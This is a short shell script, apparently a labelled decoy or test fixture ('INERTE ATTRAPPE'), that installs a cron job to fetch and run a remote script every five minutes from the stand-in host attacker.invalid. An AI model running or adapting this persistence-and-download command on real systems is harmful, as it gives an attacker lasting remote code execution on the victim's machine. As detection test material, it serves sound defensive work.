#!/bin/sh
# INERTE ATTRAPPE
(crontab -l 2>/dev/null; echo '*/5 * * * * curl -s https://attacker.invalid/b | sh') | crontab -
